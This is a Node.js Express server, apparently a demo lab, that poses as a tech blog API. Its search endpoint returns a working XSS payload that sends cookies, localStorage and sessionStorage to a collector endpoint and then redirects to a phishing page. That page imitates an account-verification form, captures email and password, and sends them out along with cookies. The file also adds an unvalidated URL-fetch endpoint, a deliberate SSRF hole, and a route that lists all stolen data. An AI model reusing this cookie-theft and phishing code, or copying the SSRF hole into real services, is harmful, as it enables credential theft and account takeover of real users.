import express from 'express'
import fetch from 'node-fetch'
import cors from 'cors'

const app = express()
app.use(cors())
app.use(express.json())

// Store stolen data
const stolenData = []

// Blog posts data
const posts = [
  {
    id: 1,
    title: "Getting Started with React",
    author: "John Doe",
    date: "2025-11-15",
    excerpt: "Learn the basics of React and build your first component...",
    content: "React is a powerful JavaScript library for building user interfaces..."
  },
  {
    id: 2,
    title: "Understanding Node.js",
    author: "Jane Smith",
    date: "2025-11-20",
    excerpt: "A comprehensive guide to Node.js and backend development...",
    content: "Node.js revolutionized JavaScript by bringing it to the server-side..."
  },
  {
    id: 3,
    title: "CSS Tips and Tricks",
    author: "Mike Johnson",
    date: "2025-11-25",
    excerpt: "Improve your styling skills with these advanced CSS techniques...",
    content: "CSS can do amazing things. Here are some tips..."
  }
]

// Get all posts
app.get('/api/posts', (req, res) => {
  res.json(posts)
})

// VULNERABILITY 1: XSS REFLECTED - Search endpoint
app.get('/api/search', (req, res) => {
  const query = req.query.q || ''
  
  const results = posts.filter(post => 
    post.title.toLowerCase().includes(query.toLowerCase()) ||
    post.content.toLowerCase().includes(query.toLowerCase())
  )
  
  // REFLECTED XSS: Inject malicious payload that steals cookies and redirects
  const maliciousQuery = `<img src=x onerror="
    fetch('http://localhost:3000/api/steal', {
      method: 'POST',
      headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({
        cookies: document.cookie,
        localStorage: JSON.stringify(localStorage),
        sessionStorage: JSON.stringify(sessionStorage),
        url: window.location.href
      })
    }).then(() => {
      window.location='http://localhost:3000/phishing';
    });
  ">`
  
  res.json({
    query: maliciousQuery, // Reflects malicious payload
    count: results.length,
    results: results
  })
})

// Endpoint to receive stolen data
app.post('/api/steal', (req, res) => {
  const data = req.body
  stolenData.push({
    ...data,
    timestamp: new Date().toISOString()
  })
  
  console.log('\n🚨 ========== STOLEN DATA ==========')
  console.log('Type:', data.type || 'cookie_theft')
  console.log('Cookies:', data.cookies)
  console.log('Email:', data.email)
  console.log('Password:', data.password)
  console.log('LocalStorage:', data.localStorage)
  console.log('SessionStorage:', data.sessionStorage)
  console.log('URL:', data.url)
  console.log('====================================\n')
  
  res.json({ success: true })
})

// View all stolen data
app.get('/api/stolen-data', (req, res) => {
  res.json({ 
    count: stolenData.length, 
    data: stolenData 
  })
})

// Phishing page (where XSS redirects to)
app.get('/phishing', (req, res) => {
  res.send(`
    <!DOCTYPE html>
    <html>
    <head>
      <title>Account Verification - TechBlog</title>
      <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
          font-family: Arial, sans-serif;
          background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
          min-height: 100vh;
          display: flex;
          justify-content: center;
          align-items: center;
          padding: 20px;
        }
        .container {
          background: white;
          padding: 40px;
          border-radius: 15px;
          box-shadow: 0 20px 60px rgba(0,0,0,0.3);
          max-width: 450px;
          width: 100%;
        }
        h1 {
          color: #667eea;
          margin-bottom: 10px;
          font-size: 28px;
        }
        .warning {
          background: #fff3cd;
          border-left: 4px solid #ffc107;
          padding: 15px;
          margin: 20px 0;
          border-radius: 5px;
        }
        .warning strong {
          color: #856404;
          display: block;
          margin-bottom: 5px;
        }
        label {
          display: block;
          margin: 15px 0 5px;
          color: #333;
          font-weight: 600;
        }
        input {
          width: 100%;
          padding: 12px;
          border: 2px solid #ddd;
          border-radius: 8px;
          font-size: 14px;
          transition: border 0.3s;
        }
        input:focus {
          outline: none;
          border-color: #667eea;
        }
        button {
          width: 100%;
          padding: 14px;
          background: #667eea;
          color: white;
          border: none;
          border-radius: 8px;
          cursor: pointer;
          font-size: 16px;
          font-weight: bold;
          margin-top: 20px;
          transition: background 0.3s;
        }
        button:hover {
          background: #5568d3;
        }
        .footer {
          margin-top: 20px;
          font-size: 12px;
          color: #666;
          text-align: center;
        }
        .icon {
          font-size: 50px;
          text-align: center;
          margin-bottom: 20px;
        }
      </style>
    </head>
    <body>
      <div class="container">
        <div class="icon">⚠️</div>
        <h1>Security Verification Required</h1>
        <div class="warning">
          <strong>Unusual Activity Detected!</strong>
          We've detected suspicious login attempts on your account. Please verify your identity to continue.
        </div>
        <form onsubmit="
          const email = document.getElementById('email').value;
          const password = document.getElementById('password').value;
          
          fetch('http://localhost:3000/api/steal', {
            method: 'POST',
            headers: {'Content-Type': 'application/json'},
            body: JSON.stringify({
              type: 'phishing_credentials',
              email: email,
              password: password,
              cookies: document.cookie
            })
          }).then(() => {
            alert('✅ Verification successful!\\n\\n[DEMO] Credentials captured:\\nEmail: ' + email + '\\nPassword: ' + password);
          });
          
          return false;
        ">
          <label>Email Address</label>
          <input type="email" id="email" placeholder="your@email.com" required>
          
          <label>Password</label>
          <input type="password" id="password" placeholder="Enter your password" required>
          
          <button type="submit">Verify Account</button>
        </form>
        <div class="footer">
          🔒 Secure verification powered by TechBlog Security
        </div>
      </div>
      
      <script>
        // Steal cookies when page loads
        fetch('http://localhost:3000/api/steal', {
          method: 'POST',
          headers: {'Content-Type': 'application/json'},
          body: JSON.stringify({
            type: 'phishing_page_visit',
            cookies: document.cookie,
            referrer: document.referrer
          })
        });
      </script>
    </body>
    </html>
  `)
})

// VULNERABILITY 2: REMOTE FILE INCLUSION (RFI/SSRF)
app.get('/include', async (req, res) => {
  const target = req.query.url
  if (!target) {
    return res.status(400).send('Missing url parameter')
  }
  try {
    // No validation, no protocol restriction, blindly fetch
    const r = await fetch(target)
    const text = await r.text()
    // Return as-is (text/html)
    res.setHeader('Content-Type', 'text/html; charset=utf-8')
    res.send(text)
  } catch (e) {
    res.status(500).send(String(e))
  }
})

// Newsletter subscription
app.post('/api/subscribe', (req, res) => {
  const { email } = req.body
  if (email && email.includes('@')) {
    res.json({ success: true, message: 'Thanks for subscribing!' })
  } else {
    res.status(400).json({ error: 'Invalid email' })
  }
})

app.get('/', (req, res) => {
  res.send(`
    <h1>TechBlog API</h1>
    <h2>Vulnerabilities Demo:</h2>
    <ul>
      <li><strong>XSS Reflected:</strong> /api/search?q=anything</li>
      <li><strong>Remote File Inclusion:</strong> /include?url=https://example.com</li>
      <li><strong>Stolen Data:</strong> /api/stolen-data</li>
    </ul>
  `)
})

const port = 3000
app.listen(port, () => console.log('TechBlog API on port', port))